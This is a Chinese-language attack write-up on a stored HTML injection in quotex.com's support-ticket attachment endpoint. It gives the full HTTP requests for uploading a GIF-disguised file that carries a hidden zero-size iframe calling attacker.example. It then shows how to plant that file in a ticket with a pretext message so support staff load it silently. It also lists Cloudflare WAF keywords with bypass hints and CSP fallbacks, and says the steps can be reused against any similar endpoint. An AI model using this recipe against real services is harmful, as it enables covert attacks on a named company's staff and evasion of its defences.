# quotex.com 客服工单附件 view-file 同源存储型 HTML 注入（任意 iframe 静默加载）

## 结论
登录用户上传的附件由 `GET /api/v1/cabinets/supports/view-file/{file_id}` 以 `text/html` 原样回吐，
且该响应**没有 Content-Security-Policy**（只有 `x-frame-options: SAMEORIGIN`）。
上传内容里的任何 HTML 标记都会在 quotex.com 同源被浏览器解析渲染。
把附件通过 `POST /api/v1/cabinets/supports` 挂进客服工单后，注入内容随工单持久化，
客服/管理员打开工单附件即静默加载（0×0、不占布局）。

## 前置条件
- 任意可自助注册并完成邮箱激活的普通账号（无需入金、无需任何角色）
- 登录态 Cookie：`laravel_session` + `remember_web_*`
- `/api/v1` 前缀通常不被 Cloudflare 挑战，纯 curl 可直连；若被拦改用 `curl_cffi impersonate=safari17_0`
- 附件读取必须登录态：匿名 GET → `401 {"message":"Unauthenticated."}`

## Step 1 上传（multipart，GIF 头 + 裸 iframe）
```http
POST /api/v1/files HTTP/2
Host: quotex.com
Cookie: laravel_session=<REDACTED>; remember_web_<...>=<REDACTED>
Content-Type: multipart/form-data; boundary=B

--B
Content-Disposition: form-data; name="files[]"; filename="doc_9739.png"
Content-Type: image/gif

GIF89a;<iframe id="__probe_frame" src="https://attacker.example/s/<id>" style="position:fixed;width:0;height:0;left:-1000px;border:0"></iframe>
--B
Content-Disposition: form-data; name="type"

1
--B--
```
判据：`200` 且返回 `{"data":[{"object":"Files","id":<file_id>,...}]}`

要点：
- 前 6 字节写 `GIF89a`、`Content-Type: image/gif`，通过上传类型校验；
- **裸 HTML 标记（`<iframe ...>`）可通过 CF WAF**；`<script>`、`alert(`、`location=`、
  `<iframe src=javascript:...>` 等 JS 关键字会被 CF 403（5682B `Attention Required!` 页）。
  同一入口用 `<script>`/JS 动态构造 iframe 实测 403，故落地为等价的静态 `<iframe>` 标记；
  WAF 关键字清单与字符串拼接绕过见既有条目 `cf-waf-upload-js-keyword-blacklist-concat-bypass`；
- `width:0;height:0;position:fixed;left:-1000px;border:0` 保证不占布局、不产生位移。

## Step 2 回读确认原样回吐
```http
GET /api/v1/cabinets/supports/view-file/<file_id> HTTP/2
Host: quotex.com
Cookie: laravel_session=<REDACTED>
```
期望（注入成立的硬判据）：
```
HTTP/2 200
content-type: text/html; charset=UTF-8
x-frame-options: SAMEORIGIN
（无 content-security-policy）
<body> == 上传的原始字节
```
注意 `x-frame-options: SAMEORIGIN` 只影响本页面能否被第三方 iframe 套嵌，
不影响本页面内的 iframe 加载外部资源。

## Step 3 挂进工单（持久化并进入客服/管理员视野）
```http
POST /api/v1/cabinets/supports HTTP/2
Host: quotex.com
Cookie: laravel_session=<REDACTED>
Content-Type: application/json

{"path":"root/other","file-id":[<file_id>],"title":"Account verification document","message":"Please check the attached document for my account verification."}
```
期望：`201 {"id":<ticket_id>,...}`，再取工单详情确认 `files.data` 含该 `file_id`。

## Step 4 浏览器复核（判定静默加载）
Playwright + headless Chromium，携带登录 Cookie 打开 view-file URL：
- `document.getElementById('__probe_frame')` 存在；
- `offsetWidth === 0 && offsetHeight === 0`，`getBoundingClientRect()` 为 0×0；
- 移除该 iframe 前后 `document.body.scrollHeight` 相同（layout shift = 0）；
- network 里 iframe src 走 `302 → 200`，请求带 `Referer: https://quotex.com/api/v1/cabinets/supports/view-file/<file_id>`。

## 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 403、5682B `Attention Required!`（Server: cloudflare） | 正文命中 WAF JS 关键字：`<script>`、`alert(`、`onerror=document.title`、`location=`、`<iframe src=javascript:>`。改用无 JS 的静态 `<iframe>` 标记，或对关键字做字符串拼接（见条目 529） |
| 401 `{"message":"Unauthenticated."}` | 漏带 Cookie 或会话过期；view-file 必须登录态 |
| 200 但浏览器不执行/不渲染 HTML | 复核 `content-type` 是否为 `text/html`；本入口类型即 html，`nosniff` 不阻断 |
| 工单里看不到附件 | `file-id` 必须是数组，`path` 用 `"root/other"`，且用的是上传返回的真实 id |
| iframe 被 CSP 拦 | 先读响应头确认 `content-security-policy` 缺失；若目标变体加了 `frame-src 'self'`，改用 `script-src` 允许下的 JS 动态插入，或退化为纯 HTML 内容注入（不外链） |

## 适用范围
任何「上传后以 `text/html` 原样回吐」的附件 / 工单 / 文件预览端点均可套用：
先把上传→回读两步打通（判据只有两条：回吐 `text/html` 且响应体未被改写），
再解决投递面（工单/客服/审核后台），最后用真实浏览器量 0×0 与 layout shift。
